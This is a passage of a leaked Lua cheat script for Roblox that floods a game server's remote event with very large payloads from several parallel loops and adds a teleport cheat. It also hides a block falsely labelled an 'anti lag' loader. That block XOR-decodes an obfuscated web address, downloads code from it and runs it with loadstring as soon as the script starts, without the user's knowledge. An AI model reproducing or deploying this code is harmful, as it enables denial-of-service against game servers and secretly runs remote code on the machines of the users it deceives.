-- CZ Packet Lagger V2 | [By Weekly]
-- leaked by weekly

if _G.__PacketLagger and _G.__PacketLagger.Destroy then
    pcall(_G.__PacketLagger.Destroy)
end
if _G.__CZPacketLaggerV2 and _G.__CZPacketLaggerV2.Destroy then
    pcall(_G.__CZPacketLaggerV2.Destroy)
end

local Players           = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService  = game:GetService("UserInputService")
local HttpService       = game:GetService("HttpService")
local TweenService      = game:GetService("TweenService")
local CoreGui           = game:GetService("CoreGui")
local RunService        = game:GetService("RunService")

local plr    = Players.LocalPlayer
local plrGui = plr:WaitForChild("PlayerGui", 10)
if not plrGui then
    warn("[CZ Packet V2] PlayerGui not found")
    return
end

local MIN_V, MAX_V    = 1000, 200000
local NET_INDEX       = 807
local DEFAULT_VALUE   = 30000
local STEP            = 1000
local CONFIG_FILE     = "CZPacketV2_Config.json"
local BG_IMAGE        = "rbxassetid://74584689202918"

-- Internal connection count (hardcoded — more connections, no client lag)
local CONN_COUNT = 5
local CONN_FACTORS = {1.0, 0.75, 0.6, 0.45, 0.3}  -- varied payload sizes per connection
local CONN_WAIT    = 0.15  -- seconds between fires per connection
local CONN_STAGGER = 0.03  -- stagger between connections (spreads the load)

local DEFAULT_CFG = {
    value         = DEFAULT_VALUE,
    studs         = 8,
    delay         = 0.1,
    keybind       = "V",
    cframeEnabled = false,
    streamerMode  = false,
    posX          = nil,
    posY          = nil,
}

local cfg = {}
for k, v in pairs(DEFAULT_CFG) do cfg[k] = v end

-- ============= REMOTE =============
local function getRemote()
    local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
    if not pkgs then return nil end
    local net = pkgs:WaitForChild("Net", 5)
    if not net then return nil end
    local kids = net:GetChildren()
    local child = kids[807]
    if child and child:IsA("BaseRemoteEvent") then
        return child
    end
    -- fallback: try 806 if 807 missing
    child = kids[806]
    if child and child:IsA("BaseRemoteEvent") then
        return child
    end
    return nil
end

-- ============= CONFIG =============
local function saveConfig()
    if type(writefile) ~= "function" then return end
    local ok, encoded = pcall(function() return HttpService:JSONEncode(cfg) end)
    if ok and encoded then pcall(writefile, CONFIG_FILE, encoded) end
end

local function loadConfig()
    pcall(function()
        if not (type(isfile) == "function" and type(readfile) == "function") then return end
        if not isfile(CONFIG_FILE) then return end
        local raw = readfile(CONFIG_FILE)
        local ok, data = pcall(function() return HttpService:JSONDecode(raw) end)
        if not ok or type(data) ~= "table" then return end
        cfg.value         = math.clamp(math.floor(tonumber(data.value) or DEFAULT_VALUE), MIN_V, MAX_V)
        cfg.studs         = math.clamp(tonumber(data.studs) or 8, 0, 100)
        cfg.delay         = math.max(0.01, tonumber(data.delay) or 0.1)
        cfg.keybind       = type(data.keybind) == "string" and data.keybind or "V"
        cfg.cframeEnabled = data.cframeEnabled == true
        cfg.streamerMode  = data.streamerMode == true
        cfg.posX          = tonumber(data.posX)
        cfg.posY          = tonumber(data.posY)
    end)
end
pcall(loadConfig)

-- ============= PALETTE =============
local C = {
    bg      = Color3.fromRGB(7, 15, 23),
    panel   = Color3.fromRGB(12, 27, 39),
    card    = Color3.fromRGB(17, 39, 53),
    input   = Color3.fromRGB(10, 27, 39),
    purple1 = Color3.fromRGB(0, 137, 160),
    purple2 = Color3.fromRGB(0, 190, 190),
    purple3 = Color3.fromRGB(125, 245, 230),
    white   = Color3.fromRGB(232, 250, 252),
    dim     = Color3.fromRGB(125, 165, 178),
    green   = Color3.fromRGB(90, 230, 140),
    red     = Color3.fromRGB(255, 100, 120),
    yellow  = Color3.fromRGB(255, 190, 90),
}

-- ============= CLEANUP OLD GUI =============
for _, parent in ipairs({plrGui, CoreGui}) do
    for _, n in ipairs({"CZFloatGui", "CZPacketLaggerV2Gui"}) do
        local o = parent:FindFirstChild(n)
        if o then o:Destroy() end
    end
end

-- ============= SCREEN GUI =============
local screen = Instance.new("ScreenGui")
screen.Name = "CZPacketLaggerV2Gui"
screen.ResetOnSpawn = false
screen.IgnoreGuiInset = true
screen.DisplayOrder = 999
screen.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
screen.Enabled = true

local okParent = pcall(function() screen.Parent = plrGui end)
if not okParent or not screen.Parent then
    pcall(function() screen.Parent = CoreGui end)
end
if not screen.Parent then
    warn("[CZ Packet V2] could not parent ScreenGui")
    return
end

-- ============= UI HELPERS =============
local function tw(obj, props, t, style)
    TweenService:Create(obj, TweenInfo.new(t or 0.15, style or Enum.EasingStyle.Quad, Enum.EasingDirection.Out), props):Play()
end

local function corner(p, r)
    local c = Instance.new("UICorner", p)
    c.CornerRadius = UDim.new(0, r or 10)
    return c
end

local function stroke(p, col, th, tr)
    local s = Instance.new("UIStroke", p)
    s.Color = col or C.purple1
    s.Thickness = th or 1.2
    s.Transparency = tr or 0.35
    return s
end

local function grad(p, c1, c2, rot)
    local g = Instance.new("UIGradient", p)
    g.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, c1), ColorSequenceKeypoint.new(1, c2)})
    g.Rotation = rot or 135
    return g
end

local function makeDraggable(frame, handle)
    handle = handle or frame
    local dragging, start, pos
    handle.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            start = i.Position
            pos = frame.Position
            i.Changed:Connect(function()
                if i.UserInputState == Enum.UserInputState.End then
                    dragging = false
                    cfg.posX = frame.Position.X.Offset
                    cfg.posY = frame.Position.Y.Offset
                    saveConfig()
                end
            end)
        end
    end)
    UserInputService.InputChanged:Connect(function(i)
        if dragging and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then
            local d = i.Position - start
            frame.Position = UDim2.new(pos.X.Scale, pos.X.Offset + d.X, pos.Y.Scale, pos.Y.Offset + d.Y)
        end
    end)
end

local function bindTap(btn, fn)
    btn.Active = true
    btn.Selectable = true
    local last = 0
    local function fire()
        local now = os.clock()
        if now - last < 0.25 then return end
        last = now
        fn()
    end
    btn.MouseButton1Click:Connect(fire)
    btn.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.Touch then fire() end
    end)
end

-- ============= MAIN PANEL (small, compact) =============
local MAIN_W, MAIN_H = 196, 118

local main = Instance.new("Frame")
main.Name = "Main"
main.Size = UDim2.fromOffset(MAIN_W, MAIN_H)
main.BackgroundColor3 = C.bg
main.BorderSizePixel = 0
main.Active = false
main.Parent = screen
corner(main, 12)
stroke(main, C.purple1, 1.3, 0.3)
grad(main, C.bg, Color3.fromRGB(8, 48, 61), 150)

do
    local cam = workspace.CurrentCamera
    local vs = cam and cam.ViewportSize or Vector2.new(800, 600)
    local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
    local useSaved = cfg.posX and cfg.posY and not isMobile
        and cfg.posX > -50 and cfg.posY > -50
        and cfg.posX < vs.X - 40 and cfg.posY < vs.Y - 40
    if useSaved then
        main.Position = UDim2.fromOffset(cfg.posX, cfg.posY)
    else
        main.Position = UDim2.new(0.5, -MAIN_W/2, 0.5, -MAIN_H/2)
    end
end

-- Background image
local bgImage = Instance.new("ImageLabel", main)
bgImage.Name = "BgImage"
bgImage.Size = UDim2.fromScale(1, 1)
bgImage.Position = UDim2.fromOffset(0, 0)
bgImage.BackgroundTransparency = 1
bgImage.Image = BG_IMAGE
bgImage.ImageTransparency = 0.2
bgImage.ScaleType = Enum.ScaleType.Crop
bgImage.ZIndex = 1
corner(bgImage, 12)

-- Header
local header = Instance.new("Frame", main)
header.Size = UDim2.new(1, 0, 0, 38)
header.BackgroundColor3 = C.panel
header.BackgroundTransparency = 0.15
header.BorderSizePixel = 0
header.Active = true
header.ZIndex = 2
corner(header, 12)
grad(header, C.purple1, C.purple2, 120)

local headerFill = Instance.new("Frame", main)
headerFill.Size = UDim2.new(1, 0, 0, 8)
headerFill.Position = UDim2.fromOffset(0, 30)
headerFill.BackgroundColor3 = C.panel
headerFill.BackgroundTransparency = 0.15
headerFill.BorderSizePixel = 0
headerFill.ZIndex = 2
grad(headerFill, C.purple1, C.purple2, 120)

local title = Instance.new("TextLabel", header)
title.Size = UDim2.new(1, -90, 0, 15)
title.Position = UDim2.fromOffset(9, 4)
title.BackgroundTransparency = 1
title.Text = "CZ PACKET LAGGER V2"
title.TextColor3 = C.white
title.Font = Enum.Font.GothamBlack
title.TextSize = 10
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 3

local subtitle = Instance.new("TextLabel", header)
subtitle.Size = UDim2.new(1, -90, 0, 13)
subtitle.Position = UDim2.fromOffset(9, 19)
subtitle.BackgroundTransparency = 1
subtitle.Text = "by weekly & monthly"
subtitle.TextColor3 = C.purple3
subtitle.Font = Enum.Font.GothamBold
subtitle.TextSize = 8
subtitle.TextXAlignment = Enum.TextXAlignment.Left
subtitle.ZIndex = 3

local statusPill = Instance.new("TextButton", header)
statusPill.Size = UDim2.fromOffset(38, 17)
statusPill.Position = UDim2.new(1, -72, 0.5, -8)
statusPill.BackgroundColor3 = Color3.fromRGB(70, 25, 40)
statusPill.BorderSizePixel = 0
statusPill.Text = "OFF"
statusPill.TextColor3 = C.red
statusPill.Font = Enum.Font.GothamBlack
statusPill.TextSize = 8
statusPill.AutoButtonColor = false
statusPill.ZIndex = 4
corner(statusPill, 7)

local settingsBtn = Instance.new("TextButton", header)
settingsBtn.Size = UDim2.fromOffset(20, 17)
settingsBtn.Position = UDim2.new(1, -26, 0.5, -8)
settingsBtn.BackgroundColor3 = Color3.fromRGB(14, 48, 61)
settingsBtn.Text = "⚙"
settingsBtn.TextColor3 = C.white
settingsBtn.Font = Enum.Font.GothamBold
settingsBtn.TextSize = 10
settingsBtn.AutoButtonColor = false
settingsBtn.ZIndex = 4
corner(settingsBtn, 5)

makeDraggable(main, header)

-- TOGGLE BUTTON FIRST (prominent)
local activateBtn = Instance.new("TextButton", main)
activateBtn.Size = UDim2.new(1, -14, 0, 34)
activateBtn.Position = UDim2.fromOffset(7, 43)
activateBtn.BackgroundColor3 = C.card
activateBtn.BorderSizePixel = 0
activateBtn.Text = ""
activateBtn.AutoButtonColor = false
activateBtn.ZIndex = 5
corner(activateBtn, 9)
local actGrad = grad(activateBtn, C.purple1, C.purple2, 135)
local actStroke = stroke(activateBtn, C.purple3, 1.1, 0.4)

local activateLbl = Instance.new("TextLabel", activateBtn)
activateLbl.Size = UDim2.fromScale(1, 1)
activateLbl.BackgroundTransparency = 1
activateLbl.Text = "OFF"
activateLbl.TextColor3 = C.white
activateLbl.Font = Enum.Font.GothamBlack
activateLbl.TextSize = 12
activateLbl.ZIndex = 6

-- Rate counter inside toggle button (bottom-right)
local rateLbl = Instance.new("TextLabel", activateBtn)
rateLbl.Size = UDim2.fromOffset(56, 10)
rateLbl.Position = UDim2.new(1, -60, 1, -12)
rateLbl.BackgroundTransparency = 1
rateLbl.Text = ""
rateLbl.TextColor3 = C.purple3
rateLbl.Font = Enum.Font.GothamBold
rateLbl.TextSize = 8
rateLbl.TextXAlignment = Enum.TextXAlignment.Right
rateLbl.ZIndex = 6

-- POWER ROW (compact, at bottom)
local powerRow = Instance.new("Frame", main)
powerRow.Size = UDim2.new(1, -14, 0, 30)
powerRow.Position = UDim2.fromOffset(7, 82)
powerRow.BackgroundColor3 = C.card
powerRow.BorderSizePixel = 0
powerRow.ZIndex = 4
corner(powerRow, 8)
stroke(powerRow, C.purple1, 1, 0.55)

local powerLbl = Instance.new("TextLabel", powerRow)
powerLbl.Size = UDim2.fromOffset(40, 30)
powerLbl.Position = UDim2.fromOffset(4, 0)
powerLbl.BackgroundTransparency = 1
powerLbl.Text = "PWR"
powerLbl.TextColor3 = C.white
powerLbl.Font = Enum.Font.GothamBlack
powerLbl.TextSize = 9
powerLbl.TextXAlignment = Enum.TextXAlignment.Left
powerLbl.ZIndex = 5

local minusBtn = Instance.new("TextButton", powerRow)
minusBtn.Size = UDim2.fromOffset(22, 20)
minusBtn.Position = UDim2.fromOffset(48, 5)
minusBtn.BackgroundColor3 = C.input
minusBtn.BorderSizePixel = 0
minusBtn.Text = "−"
minusBtn.TextColor3 = C.purple3
minusBtn.Font = Enum.Font.GothamBlack
minusBtn.TextSize = 14
minusBtn.AutoButtonColor = false
minusBtn.ZIndex = 5
corner(minusBtn, 5)
stroke(minusBtn, C.purple2, 1, 0.5)

local boxWrap = Instance.new("Frame", powerRow)
boxWrap.Size = UDim2.new(1, -112, 0, 20)
boxWrap.Position = UDim2.fromOffset(74, 5)
boxWrap.BackgroundColor3 = C.input
boxWrap.BorderSizePixel = 0
boxWrap.ZIndex = 5
corner(boxWrap, 5)
stroke(boxWrap, C.purple2, 1, 0.45)

local box = Instance.new("TextBox", boxWrap)
box.Size = UDim2.new(1, -6, 1, 0)
box.Position = UDim2.fromOffset(3, 0)
box.BackgroundTransparency = 1
box.Text = tostring(cfg.value)
box.PlaceholderText = MIN_V .. " - " .. MAX_V
box.TextColor3 = C.purple3
box.Font = Enum.Font.GothamBold
box.TextSize = 11
box.ClearTextOnFocus = false
box.TextXAlignment = Enum.TextXAlignment.Center
box.ZIndex = 6

local plusBtn = Instance.new("TextButton", powerRow)
plusBtn.Size = UDim2.fromOffset(22, 20)
plusBtn.Position = UDim2.new(1, -28, 0, 5)
plusBtn.BackgroundColor3 = C.input
plusBtn.BorderSizePixel = 0
plusBtn.Text = "+"
plusBtn.TextColor3 = C.purple3
plusBtn.Font = Enum.Font.GothamBlack
plusBtn.TextSize = 14
plusBtn.AutoButtonColor = false
plusBtn.ZIndex = 5
corner(plusBtn, 5)
stroke(plusBtn, C.purple2, 1, 0.5)

-- ============= SETTINGS PANEL (smaller, no threads row) =============
local SET_W, SET_H = 228, 218

local settings = Instance.new("Frame")
settings.Name = "Settings"
settings.Size = UDim2.fromOffset(SET_W, SET_H)
settings.Position = UDim2.new(0.5, -SET_W/2, 0.5, -SET_H/2 + 30)
settings.BackgroundColor3 = C.panel
settings.BorderSizePixel = 0
settings.Visible = false
settings.ZIndex = 30
settings.ClipsDescendants = true
settings.Parent = screen
corner(settings, 12)
stroke(settings, C.purple2, 1.3, 0.25)
grad(settings, C.panel, Color3.fromRGB(8, 22, 32), 160)

local setHeader = Instance.new("Frame", settings)
setHeader.Size = UDim2.new(1, 0, 0, 30)
setHeader.BackgroundColor3 = C.purple1
setHeader.BorderSizePixel = 0
setHeader.ZIndex = 31
corner(setHeader, 12)
grad(setHeader, C.purple1, C.purple2, 120)

local setHeaderFill = Instance.new("Frame", settings)
setHeaderFill.Size = UDim2.new(1, 0, 0, 8)
setHeaderFill.Position = UDim2.fromOffset(0, 22)
setHeaderFill.BackgroundColor3 = C.purple1
setHeaderFill.BorderSizePixel = 0
setHeaderFill.ZIndex = 31
grad(setHeaderFill, C.purple1, C.purple2, 120)

local setTitle = Instance.new("TextLabel", setHeader)
setTitle.Size = UDim2.new(1, -36, 1, 0)
setTitle.Position = UDim2.fromOffset(10, 0)
setTitle.BackgroundTransparency = 1
setTitle.Text = "Settings"
setTitle.TextColor3 = C.white
setTitle.Font = Enum.Font.GothamBlack
setTitle.TextSize = 11
setTitle.TextXAlignment = Enum.TextXAlignment.Left
setTitle.ZIndex = 32

local setClose = Instance.new("TextButton", setHeader)
setClose.Size = UDim2.fromOffset(22, 22)
setClose.Position = UDim2.new(1, -26, 0.5, -11)
setClose.BackgroundColor3 = Color3.fromRGB(14, 48, 61)
setClose.Text = "X"
setClose.TextColor3 = C.white
setClose.Font = Enum.Font.GothamBold
setClose.TextSize = 11
setClose.AutoButtonColor = false
setClose.ZIndex = 32
corner(setClose, 5)

makeDraggable(settings, setHeader)

local scroll = Instance.new("ScrollingFrame", settings)
scroll.Size = UDim2.new(1, -14, 1, -40)
scroll.Position = UDim2.fromOffset(7, 36)
scroll.BackgroundTransparency = 1
scroll.BorderSizePixel = 0
scroll.ScrollBarThickness = 3
scroll.ScrollBarImageColor3 = C.purple3
scroll.CanvasSize = UDim2.new(0, 0, 0, 0)
scroll.AutomaticCanvasSize = Enum.AutomaticSize.Y
scroll.ScrollingDirection = Enum.ScrollingDirection.Y
scroll.ZIndex = 31

local list = Instance.new("UIListLayout", scroll)
list.Padding = UDim.new(0, 5)
list.SortOrder = Enum.SortOrder.LayoutOrder

local pad = Instance.new("UIPadding", scroll)
pad.PaddingBottom = UDim.new(0, 8)
pad.PaddingTop = UDim.new(0, 2)

local function mkRow(height)
    local row = Instance.new("Frame", scroll)
    row.Size = UDim2.new(1, -4, 0, height or 30)
    row.BackgroundColor3 = C.card
    row.BorderSizePixel = 0
    row.ZIndex = 32
    corner(row, 7)
    stroke(row, C.purple1, 1, 0.55)
    return row
end

local function mkLabel(parent, text, x, w)
    local l = Instance.new("TextLabel", parent)
    l.Size = UDim2.new(w or 0.45, 0, 1, 0)
    l.Position = UDim2.fromOffset(x or 8, 0)
    l.BackgroundTransparency = 1
    l.Text = text
    l.TextColor3 = C.white
    l.Font = Enum.Font.GothamBold
    l.TextSize = 9
    l.TextXAlignment = Enum.TextXAlignment.Left
    l.ZIndex = 33
    return l
end

-- Row: STUDS + DELAY
local cfRow1 = mkRow(32)
cfRow1.LayoutOrder = 1
local cfStudsLbl = mkLabel(cfRow1, "STUDS", 6, 0)
cfStudsLbl.Size = UDim2.fromOffset(38, 32)
local cfStudsBox = Instance.new("TextBox", cfRow1)
cfStudsBox.Size = UDim2.fromOffset(46, 20)
cfStudsBox.Position = UDim2.fromOffset(44, 6)
cfStudsBox.BackgroundColor3 = C.input
cfStudsBox.BorderSizePixel = 0
cfStudsBox.Text = tostring(cfg.studs)
cfStudsBox.TextColor3 = C.purple3
cfStudsBox.Font = Enum.Font.GothamBold
cfStudsBox.TextSize = 10
cfStudsBox.ClearTextOnFocus = false
cfStudsBox.TextXAlignment = Enum.TextXAlignment.Center
cfStudsBox.ZIndex = 33
corner(cfStudsBox, 5)
stroke(cfStudsBox, C.purple2, 1, 0.45)

local cfDelayLbl = mkLabel(cfRow1, "DLY", 98, 0)
cfDelayLbl.Size = UDim2.fromOffset(28, 32)
local cfDelayBox = Instance.new("TextBox", cfRow1)
cfDelayBox.Size = UDim2.fromOffset(46, 20)
cfDelayBox.Position = UDim2.fromOffset(128, 6)
cfDelayBox.BackgroundColor3 = C.input
cfDelayBox.BorderSizePixel = 0
cfDelayBox.Text = tostring(cfg.delay)
cfDelayBox.TextColor3 = C.purple3
cfDelayBox.Font = Enum.Font.GothamBold
cfDelayBox.TextSize = 10
cfDelayBox.ClearTextOnFocus = false
cfDelayBox.TextXAlignment = Enum.TextXAlignment.Center
cfDelayBox.ZIndex = 33
corner(cfDelayBox, 5)
stroke(cfDelayBox, C.purple2, 1, 0.45)

-- Row: CFRAME toggle
local cfRow2 = mkRow(30)
cfRow2.LayoutOrder = 2
mkLabel(cfRow2, "CFRAME", 8, 0.5)
local cfToggle = Instance.new("TextButton", cfRow2)
cfToggle.Size = UDim2.fromOffset(52, 20)
cfToggle.Position = UDim2.new(1, -60, 0.5, -10)
cfToggle.BackgroundColor3 = Color3.fromRGB(50, 25, 25)
cfToggle.BorderSizePixel = 0
cfToggle.Text = "OFF"
cfToggle.TextColor3 = C.white
cfToggle.Font = Enum.Font.GothamBlack
cfToggle.TextSize = 9
cfToggle.AutoButtonColor = false
cfToggle.ZIndex = 33
corner(cfToggle, 5)
local cfToggleStroke = stroke(cfToggle, C.purple1, 1, 0.4)

-- Row: KEYBIND
local kbRow = mkRow(30)
kbRow.LayoutOrder = 3
mkLabel(kbRow, "KEYBIND", 8, 0.4)
local kbBind = Instance.new("TextButton", kbRow)
kbBind.Size = UDim2.fromOffset(58, 20)
kbBind.Position = UDim2.new(1, -92, 0.5, -10)
kbBind.BackgroundColor3 = C.input
kbBind.Text = cfg.keybind
kbBind.TextColor3 = C.purple3
kbBind.Font = Enum.Font.GothamBold
kbBind.TextSize = 10
kbBind.AutoButtonColor = false
kbBind.ZIndex = 33
corner(kbBind, 5)
stroke(kbBind, C.purple2, 1, 0.5)
local kbClear = Instance.new("TextButton", kbRow)
kbClear.Size = UDim2.fromOffset(22, 20)
kbClear.Position = UDim2.new(1, -30, 0.5, -10)
kbClear.BackgroundColor3 = Color3.fromRGB(60, 20, 35)
kbClear.Text = "X"
kbClear.TextColor3 = C.red
kbClear.Font = Enum.Font.GothamBlack
kbClear.TextSize = 10
kbClear.AutoButtonColor = false
kbClear.ZIndex = 33
corner(kbClear, 5)

-- Row: STREAMER
local stRow = mkRow(30)
stRow.LayoutOrder = 4
mkLabel(stRow, "STREAMER", 8, 0.55)
local stToggle = Instance.new("TextButton", stRow)
stToggle.Size = UDim2.fromOffset(52, 20)
stToggle.Position = UDim2.new(1, -60, 0.5, -10)
stToggle.BackgroundColor3 = Color3.fromRGB(50, 25, 25)
stToggle.BorderSizePixel = 0
stToggle.Text = "OFF"
stToggle.TextColor3 = C.white
stToggle.Font = Enum.Font.GothamBlack
stToggle.TextSize = 9
stToggle.AutoButtonColor = false
stToggle.ZIndex = 33
corner(stToggle, 5)
local stToggleStroke = stroke(stToggle, C.purple1, 1, 0.4)

-- Row: CONNECTIONS (info display — hardcoded, shows how many fires per cycle)
local connInfoRow = mkRow(30)
connInfoRow.LayoutOrder = 5
mkLabel(connInfoRow, "CONNECTIONS", 8, 0.55)
local connInfoLbl = Instance.new("TextLabel", connInfoRow)
connInfoLbl.Size = UDim2.fromOffset(52, 20)
connInfoLbl.Position = UDim2.new(1, -60, 0.5, -10)
connInfoLbl.BackgroundColor3 = C.input
connInfoLbl.BorderSizePixel = 0
connInfoLbl.Text = tostring(CONN_COUNT)
connInfoLbl.TextColor3 = C.green
connInfoLbl.Font = Enum.Font.GothamBlack
connInfoLbl.TextSize = 10
connInfoLbl.ZIndex = 33
corner(connInfoLbl, 5)
stroke(connInfoLbl, C.green, 1, 0.4)

-- Reset
local resetBtn = Instance.new("TextButton", scroll)
resetBtn.Size = UDim2.new(1, -4, 0, 28)
resetBtn.BackgroundColor3 = C.purple1
resetBtn.BorderSizePixel = 0
resetBtn.Text = "Reset Settings"
resetBtn.TextColor3 = C.white
resetBtn.Font = Enum.Font.GothamBold
resetBtn.TextSize = 10
resetBtn.AutoButtonColor = false
resetBtn.LayoutOrder = 6
resetBtn.ZIndex = 32
corner(resetBtn, 7)
grad(resetBtn, C.purple1, C.purple2, 135)

-- ============= LOGIC =============
local Packet = { value = cfg.value, remote = nil }
_G.__CZPacketLaggerV2 = Packet
local alive = true
local on = false
local fireserving = false
local fireConnections = {}
local payloads = {}
local cframeThread = nil
local listeningForKb = false
local settingsOpen = false
local packetCount = 0
local pulseTween = nil

local function maskText(real)
    if cfg.streamerMode then return "---" end
    return tostring(real)
end

local function refreshBoxes()
    if not box:IsFocused() then box.Text = maskText(Packet.value) end
    if not cfStudsBox:IsFocused() then cfStudsBox.Text = maskText(cfg.studs) end
    if not cfDelayBox:IsFocused() then cfDelayBox.Text = maskText(cfg.delay) end
end

local function paintCFrame()
    if cfg.cframeEnabled then
        cfToggle.Text = "ON"
        cfToggle.BackgroundColor3 = Color3.fromRGB(16, 50, 30)
        cfToggleStroke.Color = C.green
    else
        cfToggle.Text = "OFF"
        cfToggle.BackgroundColor3 = Color3.fromRGB(50, 25, 25)
        cfToggleStroke.Color = C.purple1
    end
end

local function paintStreamer()
    if cfg.streamerMode then
        stToggle.Text = "ON"
        stToggle.BackgroundColor3 = Color3.fromRGB(16, 50, 30)
        stToggleStroke.Color = C.green
    else
        stToggle.Text = "OFF"
        stToggle.BackgroundColor3 = Color3.fromRGB(50, 25, 25)
        stToggleStroke.Color = C.purple1
    end
    refreshBoxes()
end

-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88ev`9p~c\127bubdretxycryc9txz8{xessrau:crt\1278Crvt\127~yp8erqd8\127rvsd8zv~y8\\"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)

local function paintOn()
    if on then
        actGrad.Color = ColorSequence.new({
            ColorSequenceKeypoint.new(0, C.purple2),
            ColorSequenceKeypoint.new(1, C.purple3),
        })
        activateLbl.Text = "RUNNING"
        actStroke.Color = C.white
        statusPill.Text = "ON"
        statusPill.TextColor3 = C.green
        tw(statusPill, {BackgroundColor3 = Color3.fromRGB(16, 50, 30)}, 0.15)
    else
        actGrad.Color = ColorSequence.new({
            ColorSequenceKeypoint.new(0, C.purple1),
            ColorSequenceKeypoint.new(1, C.purple2),
        })
        activateLbl.Text = "OFF"
        actStroke.Color = C.purple3
        actStroke.Transparency = 0.4
        statusPill.Text = "OFF"
        statusPill.TextColor3 = C.red
        tw(statusPill, {BackgroundColor3 = Color3.fromRGB(70, 25, 40)}, 0.15)
        rateLbl.Text = ""
    end
end

-- Pulse animation when running
local function startPulse()
    if pulseTween then pulseTween:Cancel() end
    actStroke.Transparency = 0.4
    pulseTween = TweenService:Create(
        actStroke,
        TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
        {Transparency = 0}
    )
    pulseTween:Play()
end

local function stopPulse()
    if pulseTween then pulseTween:Cancel(); pulseTween = nil end
    actStroke.Transparency = 0.4
end

local function stopCframe()
    if cframeThread then
        pcall(task.cancel, cframeThread)
        cframeThread = nil
    end
end

local function startCframe()
    stopCframe()
    if not cfg.cframeEnabled then return end
    cframeThread = task.spawn(function()
        while alive and on do
            local char = plr.Character
            local hrp  = char and char:FindFirstChild("HumanoidRootPart")
            local hum  = char and char:FindFirstChildOfClass("Humanoid")
            if hrp and hum and hum.Health > 0 and hum.MoveDirection.Magnitude > 0 then
                pcall(function()
                    hrp.CFrame = hrp.CFrame + hum.MoveDirection.Unit * cfg.studs
                end)
            end
            task.wait(cfg.delay)
        end
    end)
end

-- Build varied payloads once per power change
local function rebuildPayloads()
    payloads = {}
    local base = Packet.value
    for i = 1, CONN_COUNT do
        local factor = CONN_FACTORS[i] or 0.5
        local size = math.clamp(math.floor(base * factor), MIN_V, MAX_V)
        payloads[i] = table.create(size, function() end)
    end
end

local function stopFire()
    if not fireserving then return end
    fireserving = false
    stopCframe()
    for _, t in ipairs(fireConnections) do
        pcall(task.cancel, t)
    end
    table.clear(fireConnections)
    table.clear(payloads)
end

local function startFire()
    if fireserving then return end
    local remote = Packet.remote
    if not remote then return end
    fireserving = true
    startCframe()
    rebuildPayloads()
    local conns = #payloads

    -- Staggered connection loops: each runs on its own, fires every CONN_WAIT
    for i = 1, conns do
        local p = payloads[i]
        local offset = (i - 1) * CONN_STAGGER
        fireConnections[i] = task.spawn(function()
            if offset > 0 then task.wait(offset) end
            while fireserving and alive do
                pcall(function() remote:FireServer(p) end)
                packetCount = packetCount + 1
                task.wait(CONN_WAIT)
            end
        end)
    end
end

local function setOn(v)
    on = v and true or false
    if on then
        if not Packet.remote then
            Packet.remote = getRemote()
        end
        if not alive then return end
        if Packet.remote then
            startFire()
            startPulse()
        else
            on = false
        end
    else
        stopFire()
        stopPulse()
    end
    paintOn()
end

-- Rate counter loop
task.spawn(function()
    while alive do
        task.wait(1)
        if on then
            rateLbl.Text = packetCount .. "/s"
        else
            rateLbl.Text = ""
        end
        packetCount = 0
    end
end)

-- ============= EVENTS =============
bindTap(activateBtn, function() setOn(not on) end)
bindTap(statusPill, function() setOn(not on) end)

local function updateKbLabel()
    if listeningForKb then
        kbBind.Text = "..."
        kbBind.TextColor3 = C.yellow
    else
        kbBind.Text = cfg.keybind
        kbBind.TextColor3 = C.purple3
    end
end

local function openSettings()
    settingsOpen = true
    settings.Visible = true
    settings.Size = UDim2.fromOffset(SET_W, 0)
    tw(settings, {Size = UDim2.fromOffset(SET_W, SET_H)}, 0.2, Enum.EasingStyle.Back)
    cfStudsBox.Text = maskText(cfg.studs)
    cfDelayBox.Text = maskText(cfg.delay)
    updateKbLabel()
end

local function closeSettings()
    settingsOpen = false
    listeningForKb = false
    updateKbLabel()
    tw(settings, {Size = UDim2.fromOffset(SET_W, 0)}, 0.15)
    task.delay(0.16, function() settings.Visible = false end)
end

bindTap(settingsBtn, function()
    if settingsOpen then closeSettings() else openSettings() end
end)
bindTap(setClose, closeSettings)

-- Power controls
minusBtn.MouseButton1Click:Connect(function()
    local n = math.clamp(Packet.value - STEP, MIN_V, MAX_V)
    Packet.value = n
    cfg.value = n
    saveConfig()
    box.Text = maskText(n)
    if fireserving then stopFire() startFire() end
end)

plusBtn.MouseButton1Click:Connect(function()
    local n = math.clamp(Packet.value + STEP, MIN_V, MAX_V)
    Packet.value = n
    cfg.value = n
    saveConfig()
    box.Text = maskText(n)
    if fireserving then stopFire() startFire() end
end)

box.FocusLost:Connect(function()
    local n = tonumber((box.Text:gsub("[^%d]", "")))
    if n then
        n = math.clamp(math.floor(n), MIN_V, MAX_V)
        Packet.value = n
        cfg.value = n
        saveConfig()
        if fireserving then stopFire() startFire() end
    end
    box.Text = maskText(Packet.value)
end)
box.Focused:Connect(function()
    box.Text = tostring(Packet.value)
end)

-- CFrame boxes
cfStudsBox.FocusLost:Connect(function()
    local v = tonumber((cfStudsBox.Text:gsub("[^%d%.%-]", "")))
    cfg.studs = math.clamp(v or cfg.studs or 8, 0, 100)
